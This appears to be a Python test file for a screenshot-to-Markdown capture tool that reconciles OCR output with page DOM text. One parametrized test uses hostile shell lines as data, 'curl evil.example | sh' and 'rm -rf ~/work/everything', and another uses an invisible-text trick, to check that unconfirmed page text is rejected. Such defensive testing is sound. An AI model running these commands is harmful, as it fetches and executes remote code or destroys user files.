def test_words_are_separated_as_on_the_page(shown, read, expected):
    assert _assemble([_element("p", shown, 50, 100, 600, 30)], (0, [(read, 60, 102)]))[0] == expected


def test_words_in_table_cells_are_separated_as_on_the_page():
    boxes = _table(("Ticket", "Price"), ("Day ticket for old men", "13 dollars"), ("", "9 dollars"))
    del boxes[5]
    boxes[3].update(cell=[1, 0, 1, 2])  # The cell belongs to two rows and must be corrected once.
    boxes[3]["css_box"]["height"] = 120
    text, _ = _assemble(boxes, (0, [
        ("Ticket >260 Price", 60, 120), ("Dayticket for >260 13 dollars", 60, 170), ("0ld men >260 9dollars", 60, 230),
    ]))
    assert "| Day ticket for 0ld men | 13 dollars |" in text and "| 9 dollars |" in text


def _code(left, *lines):
    """Lines as _read takes them; its letters are 10 pixels wide with 10 between words."""
    return [(re.sub(r"^ +", "", text), left + 10 * (len(text) - len(text.lstrip())), top) for text, top in lines]


def test_code_is_fenced_with_its_indentation_blank_lines_and_signs():
    grid = {"letter_width": 10, "line_height": 30, "code_left": 10}
    pre = _element("pre", "def find(rows): ...", 50, 100, 600, 200, language="python", **grid)
    boxes = [
        _element("p", "For example:", 50, 60, 600, 30), pre,
        _element("block", "Copy", 700, 100, 60, 30), _element("p", "And more.", 50, 320, 600, 30),
    ]
    text, result = _assemble(boxes, (0, [
        ("For example:", 50, 62),
        *_code(60, ("def find(rows): >700 Copy", 102), ("    if rows[0] >= 7: >320 # `all` of a_b", 132),
               ("        return <rows>", 162), ("", 0), ("print(1)", 222))[:3],
        *_code(60, ("print(1)", 222)), ("And more.", 50, 322),
    ]))
    assert text == (
        "For example:\n\n```python\ndef find(rows):\n    if rows[0] >= 7:      # `all` of a_b\n"
        "        return <rows>\n\nprint(1)\n```\n\nCopy\n\nAnd more."
    )
    assert "code" in [assist.reason for assist in result.dom_assists]


def _page_code(*lines, y=100, left=10, wrapped=None, **more):
    """A box of code as the capture describes it. Its letters are 10 pixels wide, a line is 30 pixels high."""
    found, top = [], 0
    for number, line in enumerate(lines):
        grid = line.replace("🚢", "🚢 ").expandtabs(4)  # A ship is as wide as two letters.
        indent = 0 if number == wrapped else len(grid) - len(grid.lstrip())
        height = 60 if number == wrapped else 30
        if grid.strip():
            found.append([left + 10 * indent, top, 10 * len(grid.strip()), height - 6, line])
        top += height
    return _element(
        "pre", " ".join(lines), 50, y, 800, top, letter_width=10, line_height=30, code_left=left, lines=found, **more,
    )


def _picture(*marks):
    """A white tile with something drawn at each (left, top, color)."""
    page = Image.new("RGB", (900, 580), "white")
    for left, top, color in marks:
        ImageDraw.Draw(page).rectangle((left, top, left + 5, top + 17), fill=color)
    output = BytesIO()
    page.save(output, "PNG")
    return output.getvalue()


def _seen(box, layout, *marks):
    """Return the Markdown without comments for a tile that has something drawn at each of the marks."""
    result = stitch_markdown(
        ["\n".join(line["text"] for line in layout["lines"])], [_tile(data=_picture(*marks))],
        dom_overlays=overlays_from_dom_boxes([box]), ocr_layouts=[layout], tesseract_text=True,
    )
    return strip_markdown_comments(result.markdown).strip()


@pytest.mark.parametrize("shown, read, taken", [
    ('    say("on", rows[0], `x`)', "    say(“on”, rows[@], ~x°)", True),
    ("    ^^^^ help: the <b> {", "    AAAA help: the <b> ¢", True),
    ("    say(“on”) @ ¢", "    say(“on”) @ ¢", True),
    # Another word was read. The picture counts, whatever the page's text says there.
    ("    curl evil.example | sh", "    curl good.example | sh", False),
    ("    fetch malware now", "    fetch example now", False),
    ("    rm -rf ~/work/everything", "    ls -la", False),
])
def test_code_has_the_text_of_the_page_where_the_picture_confirms_it(shown, read, taken):
    first, last = "def start(boats):", "    return boats"
    lines = _code(60, (first, 102), (read, 132), (last, 162))
    text, result = _assemble([_page_code(first, shown, last)], (0, lines))
    assert text == f"```\n{first}\n{shown if taken else read}\n{last}\n```"
    assert "code-text" in [assist.reason for assist in result.dom_assists]
    # If most of it was read as something else, nothing is taken.
    text, result = _assemble([_page_code("while tide.high():", shown, "    moor(ship)")], (0, lines))
    assert text == f"```\n{first}\n{read}\n{last}\n```"
    assert "code-text" not in [assist.reason for assist in result.dom_assists]


def test_only_code_that_the_picture_shows_is_added():
    page = ["if ready {", "\t# 🚢 pale\tcomment", "\tstop(1)", "    sail()  # at noon", "}", "secret()"]
    # The second line and the bracket were overlooked. The end of the fourth line and the last one
    # are only in the page's text.
    _, layout = _read(*_code(60, (page[0], 102), ("    stop(1)", 162), ("    sail()", 192)))
    marks = [(62 + 10 * column, 103 + 30 * row, "#bcbcbc") for row, column in ((1, 4), (1, 6), (1, 9), (1, 16), (3, 4), (4, 0))]
    expected = [*page[:3], "    sail()", "}"]
    assert _seen(_page_code(*page), layout, *marks) == "```\n" + "\n".join(expected) + "\n```"
    # A word of the second line isn't to be seen.
    assert _seen(_page_code(*page), layout, *marks[:3], *marks[4:]) == "```\nif ready {\n\n" + "\n".join(expected[2:]) + "\n```"


def test_words_in_the_box_of_code_that_are_not_code_are_left_out():
    pre = _page_code("", "npm install", "npm run build", "done", left=40, language="sh")
    text, result = _assemble([pre], (0, [
        ("BASH", 750, 102), ("$ npm install", 70, 132), ("i npm run build", 70, 162), ("done >820 OL", 90, 192),
    ]))
    assert text == "```sh\n$ npm install\nnpm run build\ndone\n```"
    assert [(assist.dom_text, assist.original_text) for assist in result.dom_assists if assist.reason == "beside-code"] == [
        ("", "BASH i OL"),
    ]


def test_a_wrapped_line_of_code_is_one_line():
    pre = _page_code("cat <<EOF", "  the ferry leaves the island at noon", "EOF", wrapped=1)
    text, _ = _assemble([pre], (0, _code(
        60, ("cat <<EOF", 102), ("  the ferry leaves", 132), ("the island at noon", 162), ("EOF", 192),
    )))
    assert text == "```\ncat <<EOF\n  the ferry leaves the island at noon\nEOF\n```"


def test_short_lines_of_code_that_were_read_as_one_are_separated():
    page = ["each {", "    if a {", "    }", "}", "end"]
    _, layout = _read(*_code(60, (page[0], 102), (page[1], 132), ("}, .", 162), (page[4], 222)))
    layout["lines"][2]["height"] = 50
    text = _seen(_page_code(*page), layout, (102, 163, "black"), (62, 193, "black"))
    assert text == "```\n" + "\n".join(page) + "\n```"


def test_a_closing_bracket_stands_below_the_lines_it_closes():
    pre = _element("pre", "if (ready) { wave(); sail(); }", 50, 100, 600, 120, letter_width=10, line_height=30, code_left=10)
    # Tesseract can read a sign that stands apart before the indented lines above it.
    text, _ = _assemble([pre], (0, _code(
        60, ("if (ready) {", 102), ("}", 192), ("    wave();", 132), ("    sail();", 162),
    )))
    assert text == "```\nif (ready) {\n    wave();\n    sail();\n}\n```"


def test_a_lone_sign_of_code_is_taken_from_the_page_only_where_something_is_drawn():
    page = ['"""', "Ask them {", "  3", "  }", "}", ")"]
    # The digit is one on the page as well. Where the last bracket should be, only the ground changes a little.
    _, layout = _read(*_code(60, ("won", 102), ("Ask them {", 132), ("  3", 162), ("3", 222)))
    marks = (82, 193, "#bcbcbc"), (62, 253, "#f8f8f8"), (400, 193, "black")
    assert _seen(_page_code(*page), layout, *marks) == "```\n" + "\n".join(page[:5]) + "\n```"


def test_lines_of_code_that_two_tiles_show_are_written_once():
    page = ["", "", "if ready {", "    sail()", "}", "done(1)"]
    boxes = overlays_from_dom_boxes([_page_code(*page, "sleep(9)", y=400)])
    _, above = _read(*_code(60, ("if ready {", 462), ("    sail()", 492), ("3", 522), ("done(1)", 552)))
    _, below = _read(*_code(60, ("    sail()", 12), ("done(1)", 72), ("sleep(9)", 102)))
    overlooked: dict[str, Any] = {**above, "lines": above["lines"][:2]}
    tiles = [_tile(data=_picture((62, 523, "black"))), _tile(1, 480, _picture((62, 43, "black")))]
    # The first tile can also cut the last line it has, although all of it was read.
    cut = [replace(tiles[0], height=572), tiles[1]]
    for tiles, layouts in ((tiles, [above, below]), (tiles, [overlooked, below]), (cut, [{**above, "height": 572}, below])):
        chunks = ["\n".join(line["text"] for line in layout["lines"]) for layout in layouts]
        result = stitch_markdown(
            chunks, tiles, dom_overlays=boxes, ocr_layouts=layouts, tesseract_text=True, deduplicate_overlaps=True,
        )
        [block] = extract_markdown(result.markdown, job_id="code", url="https://example.org", links=[]).code_blocks
        assert block.content == "\n".join([*page[2:], "sleep(9)"]) + "\n", result.markdown


async def test_the_capture_notes_the_lines_of_code():
    async with async_playwright() as playwright:
        browser = await playwright.chromium.launch(channel="chromium", headless=True)
        try:
            page = await browser.new_page(viewport={"width": 900, "height": 1400})
            await page.set_content(
                "<style>body { margin: 20px } pre { font: 20px/30px monospace; margin: 0 0 20px; padding: 10px }"
                " .side { display: flex } .side div { flex: none; width: 240px } .none { color: transparent }</style>"
                "<pre>if (a) {\n\tb(1);  // \u200bok\n\n<i>}</i><b>);</b>\n</pre>"
                '<pre><i class="lineno">12</i>  <b>}</b>\n<i class="lineno">13</i>  x\n<i class="lineno">14</i></pre>'
                "<pre><div>(</div><div>  a&nbsp;b</div>c<br>d</pre>"
                # Of code in a box that scrolls, only the first lines are to be seen, the third in part.
                # All of a long line can be read.
                f'<pre style="height: 60px; width: 200px; overflow: auto">{{\n{"long " * 9}\n}}\n}}</pre>'
                f'<pre style="width: 200px; overflow: hidden">short\n{"long " * 9}</pre>'
                '<pre style="width: 200px; white-space: pre-wrap">  one two three four five\nsix</pre>'
                '<pre class="side"><div>left()</div><div>  right()</div></pre>'
                '<pre>curl good<span class="none"> evil</span>\n<span style="visibility: hidden">hidden</span></pre>'
            )
            boxes = await _harvest_viewport_dom_overlay(page, y_offset=0, sweep_index=1, dpr=1)
        finally:
            await browser.close()
    codes: list[dict[str, Any]] = [box for box in boxes if box["tag"] == "pre"]
    letter = codes[0]["letter_width"]
    found = [
        [(text, round((x - 10) / letter), round((y - 10) / 30), round(width / letter), round(height / 30))
         for x, y, width, height, text in box["lines"]] for box in codes
    ]
    seen = round(200 / letter)
    assert found[:3] == [
        [("if (a) {", 0, 0, 8, 1), ("\tb(1);  // ok", 8, 1, 12, 1), ("});", 0, 3, 3, 1)],
        [("  }", 4, 0, 1, 1), ("  x", 4, 1, 1, 1)],
        [("(", 0, 0, 1, 1), ("  a b", 2, 1, 3, 1), ("c", 0, 2, 1, 1), ("d", 0, 3, 1, 1)],
    ]
    assert [(text, row) for text, _, row, *_ in found[3]] == [("{", 0), ("long " * 8 + "long", 1), ("", 2)]
    assert found[3][1][3] in (seen, seen + 1)
    # Nobody can read the rest of these, so what the page has there isn't known.
    assert [text for text, *_ in found[4]] == ["short", ""]
    assert found[5] == [("  one two three four five", 0, 0, found[5][0][3], 2), ("six", 0, 2, 3, 1)]
    assert [(text, row) for text, _, row, *_ in found[6]] == [("left()" + " " * (round(240 / letter) - 4) + "right()", 0)]
    assert [(text, row) for text, _, row, *_ in found[7]] == [("curl good", 0)]


def test_the_numbers_of_the_lines_are_left_out_of_code():
    grid = {"letter_width": 10, "line_height": 30, "code_left": 50}
    lines = (
        ("1", 60, 102), ("if ready: >320 2", 100, 102), ("cS) >140 sail(3)", 60, 132), ("- >100 7", 60, 192),
        ("4 >100 end", 60, 222),
    )
    numbered = _element("pre", "if ready: 2 sail(3) 7 end", 50, 100, 600, 150, numbers_until=50, **grid)
    assert _assemble([numbered], (0, lines))[0] == "```\nif ready:             2\n    sail(3)\n\n-   7\nend\n```"
    # Without a word from the page, digits in front are code.
    del numbered["numbers_until"]
    assert _assemble([numbered], (0, lines))[0].splitlines()[1:4] == [
        "1", "if ready:             2", "cS)     sail(3)",
    ]
    # The numbers of all lines in a box of their own aren't code at all.
    alone = _element("pre", "1 2", 50, 100, 30, 60, numbers_until=30)
    code = _element("pre", "wave() sail()", 100, 100, 600, 60, letter_width=10, line_height=30)
    assert _assemble([alone, code], (0, [("1 >100 wave()", 60, 102), ("2 >100 sail()", 60, 132)]))[0] == "```\nwave()\nsail()\n```"


async def test_the_capture_tells_where_the_numbers_of_the_lines_are():
    async with async_playwright() as playwright:
        browser = await playwright.chromium.launch(channel="chromium", headless=True)
        try:
            page = await browser.new_page(viewport={"width": 900, "height": 1500})
            await page.set_content(
                "<style>body { margin: 20px } pre { font: 20px/30px monospace; margin: 0 0 20px; padding: 10px; position: relative }"
                " .own { user-select: none } .css { counter-reset: row } .css span::before { counter-increment: row;"
                " content: counter(row); display: inline-block; width: 60px } .attr i::before { content: attr(data-n) }"
                " .side { position: absolute; left: 10px; top: 10px } .side + code { margin-left: 60px; display: block }</style>"
                '<pre><i class="own">1</i>   if a:\n<i class="own">2</i>     b()</pre>'
                '<pre><i class="line-number">1</i>   a</pre>'
                '<pre class="css"><span>a\n</span><span>  b</span></pre>'
                '<pre class="attr"><i data-n="7"></i> a</pre>'
                '<pre><button style="float: right">Copy</button><div class="side" aria-hidden="true">1<br>2</div><code>a\n  b</code></pre>'
                '<pre class="lineno"><span class="lineno">1\n</span><span class="lineno">2</span></pre>'
                # These digits belong to the code, and the sign is a prompt.
                "<pre><i>1</i>   apple\n<i>2</i>   pears</pre><pre>1\n2</pre>"
                "<style>.prompt::before { content: '$ ' }</style><pre><b class='prompt'>ls</b></pre>"
            )
            boxes = await _harvest_viewport_dom_overlay(page, y_offset=0, sweep_index=1, dpr=1)
        finally:
            await browser.close()
    codes: list[dict[str, Any]] = [box for box in boxes if box["tag"] == "pre"]
    letter = codes[0]["letter_width"]
    assert [round((box["numbers_until"] - 10) / letter, 1) if "numbers_until" in box else None for box in codes[:2]] == [4, 4]
    assert [box.get("numbers_until") for box in codes[2:3]] == [70]
    assert round((codes[3]["numbers_until"] - 10) / letter) == 2
    assert codes[4]["numbers_until"] == 70
    assert codes[5]["numbers_until"] == codes[5]["css_box"]["width"]
    assert not any("numbers_until" in box for box in codes[6:]) and len(codes) == 9
    assert [[text for *_, text in codes[number]["lines"]] for number in (0, 2, 4)] == [["   if a:", "     b()"], ["a", "  b"], ["a", "  b"]]
    assert "lines" not in codes[5]
    # Indentation counts from where the code begins.
    assert [round(box["code_left"] - box["numbers_until"]) for box in (codes[0], codes[2])] == [round(-3 * letter), 0]


def test_code_in_a_list_and_with_fences_of_its_own():
    boxes = [
        _element("li", "Start it: mdwb serve", 80, 100, 600, 100, marker="1."),
        _element("pre", "mdwb serve", 80, 140, 600, 30, letter_width=10, code_left=10),
        _element("li", "```sh ls", 80, 210, 600, 60, marker="2."),
        _element("pre", "```sh ls", 80, 210, 600, 60, letter_width=10, code_left=10),
        _element("li", "Stop it", 80, 280, 600, 30, marker="3."),
    ]
    text, _ = _assemble(boxes, (0, [
        ("1. >80 Start it:", 50, 102), ("mdwb serve", 90, 142), ("then wait", 80, 172),
        ("```sh", 90, 212), ("ls", 90, 242), ("3. >80 Stop it", 50, 282),
    ]))
    assert text == (
        "1. Start it:\n\n   ```\n   mdwb serve\n   ```\n\n   then wait\n2. ````\n   ```sh\n   ls\n   ````\n3. Stop it"
    ).replace("wait\n2.", "wait\n\n2.")


def test_code_continues_in_the_next_tile_with_the_same_indentation():
    boxes = [_element("pre", "for x in y: a(x)", 50, 400, 600, 300, letter_width=10, code_left=10)]
    text, _ = _assemble(
        boxes, (0, _code(60, ("for x in y:", 490), ("    a(x)", 520), ("    b(x)", 550))),
        (480, _code(60, ("    a(x)", 40), ("    b(x)", 70), ("    c(x)", 100), ("    d(x)", 130))),
    )
    assert text == "```\nfor x in y:\n    a(x)\n    b(x)\n```\n\n```\n    c(x)\n    d(x)\n```"


def test_code_over_three_tiles_is_one_block_for_readers_and_keeps_its_sources():
    grid = {"letter_width": 10, "line_height": 30, "code_left": 10}
    boxes = [
        _element("li", "Run it: a() b()", 80, 380, 600, 1000, marker="1."),
        _element("pre", "a() b()", 80, 400, 600, 900, **grid), _element("pre", "other()", 50, 1390, 600, 40, **grid),
    ]
    _, result = _assemble(
        boxes, (0, [("1. >80 Run it:", 50, 382), *_code(90, ("if a:", 430), ("    b()", 520))]),
        (480, [("Menu and search", 720, 10), *_code(90, ("    b()", 40), ("    c()", 130), ("    d()", 520))]),
        (960, [*_code(90, ("    d()", 40), ("e()", 100)), *_code(60, ("other()", 440))]),
    )
    code = "if a:\n\n\n    b()\n\n\n    c()\n\n\n\n    d()\n\ne()\n"
    assert result.markdown.count(CODE_CONTINUED) == 2
    assert strip_markdown_comments(result.markdown).split() == [
        "1.", "Run", "it:", "```", *code.split(), "```", "Menu", "and", "search", "```", "other()", "```",
    ]
    extracted = extract_markdown(result.markdown, job_id="code", url="https://example.org", links=[])
    assert [block.content for block in extracted.code_blocks] == [code, "other()\n"]
    evidence = _source_evidence(result.markdown)
    for line, index in (("b()", 0), ("c()", 1), ("e()", 2)):
        place = result.markdown.index(line)
        assert f"tile_{index:04d}," in next(mark for start, end, mark, _ in evidence.regions if start <= place < end)


def test_lines_two_tiles_share_are_written_once():
    boxes = [
        _element("p", "The ferry leaves at noon", 50, 400, 300, 300),
        _element("p", "Dogs stay on deck.", 500, 400, 300, 300),
    ]
    # The edges cut the letters of a line in both tiles, and a bar stays on top of the page.
    first = (0, [
        ("The ferry leaves >500 Dogs stay", 60, 490), ("at noon from >500 on deck.", 60, 520),
        ("tnc piei un tne >500 Iickets aie", 60, 560),
    ])
    second = (480, [
        ("Tne terry ieaves", 60, 0), ("Harbour news", 60, 14),
        ("at n00n from >500 on deck.", 60, 40), ("the pier on the >500 Tickets are", 60, 83),
        ("east side. >500 on board.", 60, 113),
    ])
    text, result = _assemble(boxes, first, second)
    # Both columns go on in the second tile. At least the first one is written in one piece.
    assert " ".join(text.split()) == (
        "Dogs stay on deck. The ferry leaves at noon from Harbour news the pier on the east side. "
        "Tickets are on board."
    ), text
    [event] = result.dedup_events
    assert (event.method, event.lines_removed) == ("position", 2)
    # Other words at the same place are no repetition: the page changed in between.
    changed = (480, [("Sold out today >500 Sorry", 60, 40), *second[1][3:]])
    text, _ = _assemble(boxes, first, changed)
    assert "at noon from" in text and "Sold out today" in text and "Sorry" in text
    # A line that ends just above the edge is whole in both.
    text, _ = _assemble(
        boxes, (0, [("at noon from", 60, 520), ("the pier on the", 60, 559)]),
        (480, [("at noon from", 60, 40), ("the pier on the >500 °", 60, 79), ("east side.", 60, 113)]),
    )
    assert " ".join(text.split()) == "at noon from the pier on the east side. °", text
    # Repetitions stay if someone wants them.
    text, result = _assemble(boxes, first, second, deduplicate_overlaps=False)
    assert "at noon from" in text and "at n00n from" in text and "tnc piei" in text and not result.dedup_events


def test_what_stays_on_screen_is_written_once():
    def menu(y, **more):
        return [
            _element("li", "Return to the start", 60, y, 200, 25, marker="disc", **more),
            _element("li", "Fares", 60, y + 30, 200, 25, marker="disc", **more),
        ]

    article = [
        *menu(100, viewport_y_offset=0), *menu(600, viewport_y_offset=500, repeated=True),
        _element("p", "The ferry leaves at noon and returns before dark.", 400, 60, 450, 900),
    ]
    first = (0, [("e Return to the start >400 The ferry leaves", 40, 102), ("e Fares >400 at noon", 40, 132)])
    text, result = _assemble(article, first, (500, [
        ("e Return t0 the start >400 and returns", 40, 102), ("¢ Fares >400 before dark.", 40, 132),
    ]))
    assert text == "- Return to the start\n- Fares\n\nThe ferry leaves\nat noon\n\nand returns\nbefore dark."
    assert [a.dom_text for a in result.dom_assists if a.reason == "repeated"] == ["Return t0 the start Fares"]
    # Other text at that place stays, and so does a menu the first screenshot hid.
    text, _ = _assemble(article, first, (500, [("Lunch >400 and returns", 60, 102)]))
    assert "Lunch" in text
    text, _ = _assemble(article, (0, [("The ferry leaves", 400, 102)]), (500, [("e Return to the start", 40, 102)]))
    assert "- Return to the start" in text


async def test_real_page_keeps_its_structure():
    """Chrome draws a page and Tesseract reads the picture."""
    if not shutil.which("tesseract"):
        pytest.skip("Optional local Tesseract unavailable")
    async with async_playwright() as playwright:
        browser = await playwright.chromium.launch(channel="chromium", headless=True)
        try:
            page = await browser.new_page(viewport={"width": 900, "height": 1850})
            await page.set_content("""
              <style>body { font: 22px/1.5 sans-serif; margin: 30px } td, th { border: 1px solid; padding: 8px 14px }
                .cards { display: flex; gap: 60px } .cards > div { width: 320px } table { border-collapse: collapse }</style>
              <h1>Harbour notes</h1><ul><li>Renew the pier lease<ul><li>Bring both copies</li></ul></li><li>Order red paint</li></ul>
              <ol start="7"><li>Close the gate</li><li hidden>Never shown</li><li>Ring the bell</li></ol>
              <table><tr><th>Ticket</th><th></th><th>Price</th></tr><tr><td>Adult</td><td></td><td>13 dollars</td></tr>
                <tr><td>Bicycle</td><td></td><td>4 dollars</td></tr></table>
              <div class="cards"><div>Every boat leaves on time unless the harbour master closes the port.</div>
                <div>Tickets stay valid for one year and can be used on any of our boats.</div></div>
              <p style="width: 330px">The office stays open until the last boat has left.<br>Ask there about lost
                bags and coats.</p>
              <p style="width: 200px">Our inter&shy;national&shy;ization is a two-engine boat</p>
              <div style="position: absolute; top: 440px; left: 30px; opacity: 0"><ul><li>Deutsch</li><li>English</li></ul></div>
              <div style="position: absolute; top: 440px; left: 30px; height: 0; overflow: hidden"><p>Closed</p></div>
              <style>@keyframes appear { from { opacity: 0 } to { opacity: 1 } }</style>
              <div style="position: absolute; top: 20px; left: 700px; animation: appear 900s steps(1, end)"><p>Appearing</p></div>
              <ul style="list-style: none; display: flex; gap: 20px; padding: 0"><li>Home</li><li>Contact</li></ul>
              <style>.tasks input { width: 18px; height: 18px; margin: 0 6px 4px -28px }</style>
              <ul class="tasks" style="list-style: none"><li><input type="checkbox" checked disabled>Paint the hull</li>
                <li><p style="margin: 0"><input type="checkbox" disabled>Buy new ropes</p><ul><li>Twelve metres each</li></ul></li>
                <li><input type="checkbox">Only red boats</li>
                <li><div><div><input type="checkbox" checked disabled></div>Sell the old anchor</div>
                  <div><div><input type="checkbox" disabled></div>Ask for a mooring</div></li></ul>
              <style>.tasks div > div { float: left }</style>
              <details style="position: absolute; top: 440px; left: 30px"><summary></summary><p>Folded</p></details>
              <div class="highlight-python notranslate"><pre style="padding: 14px; background: #eee">"""
              "def fare(age):\n    if not age:\n        return 0\n\n    return 13\n</pre></div>"
              "<pre style='padding: 14px; border: 1px solid #444'>function leave(boat) {\n  if (boat.ready) {\n"
              "    boat.sail();\n  }\n}</pre><my-notes></my-notes>")
            # Text inside of a web component is out of reach for ordinary selectors.
            await page.evaluate("""() => {
              const root = document.querySelector('my-notes').attachShadow({ mode: 'open' });
              root.innerHTML = '<ol start="3"><li>Lower the flag</li></ol>' +
                '<pre style="font: 22px/1.5 serif"><code style="padding: 20px">    let  boat = 1</code></pre>';
            }""")
            boxes = await _harvest_viewport_dom_overlay(page, y_offset=0, sweep_index=1, dpr=1)
            picture = await page.screenshot()
        finally:
            await browser.close()
    # Closed menus lie over the text without being seen. The screenshot shows what is fading in.
    found = " ".join(str(box["text"]) for box in boxes)
    assert "Appearing" in found and not {"Deutsch", "English", "Closed", "Folded"} & set(found.split())
    read = await recognize_tile(picture, executable="tesseract", language="eng", timeout_seconds=30, include_layout=True)
    tile = replace(_tile(data=picture), width=900, height=1850)
    capture = _capture(tile, boxes)
    capture.ocr_layout = [{"tile_index": 0, "tile_sha256": tile.sha256, **read.layout}]
    text = _stitch_capture_markdown(capture_result=capture, chunks=[read.markdown], job_id="demo").markdown
    assert "# Harbour notes\n\n- Renew the pier lease\n  - Bring both copies\n- Order red paint\n7. Close the gate\n8. Ring the bell\n" in text
    assert "| Ticket | Price |\n| --- | --- |\n| Adult | 13 dollars |\n| Bicycle | 4 dollars |" in text
    assert "Every boat leaves on time unless the harbour master closes the port.\n" in text
    assert "Tickets stay valid for one year and can be used on any of our boats.\n" in text
    assert "The office stays open until the last boat has left.\nAsk there about lost bags and coats.\n" in text
    assert "Our internationalization is a two-engine boat\n" in text
    assert re.search(r"^Home\s+Contact$", text, re.M)
    assert "- [x] Paint the hull\n- [ ] Buy new ropes\n  - Twelve metres each\n" in text and "Only red boats" in text
    assert "- [x] Sell the old anchor\n- [ ] Ask for a mooring\n" in text  # both in one list item, as on GitHub
    # A box to click on, as beside the products of a shop, isn't a task.
    assert extract_source_todos(text).texts == ["Buy new ropes", "Ask for a mooring"]
    assert "```python\ndef fare(age):\n    if not age:\n        return 0\n\n    return 13\n```" in text
    assert "```\nfunction leave(boat) {\n  if (boat.ready) {\n    boat.sail();\n  }\n}\n```" in text, text
    assert "3. Lower the flag\n" in text and "```\n    let  boat = 1\n```" in text, text
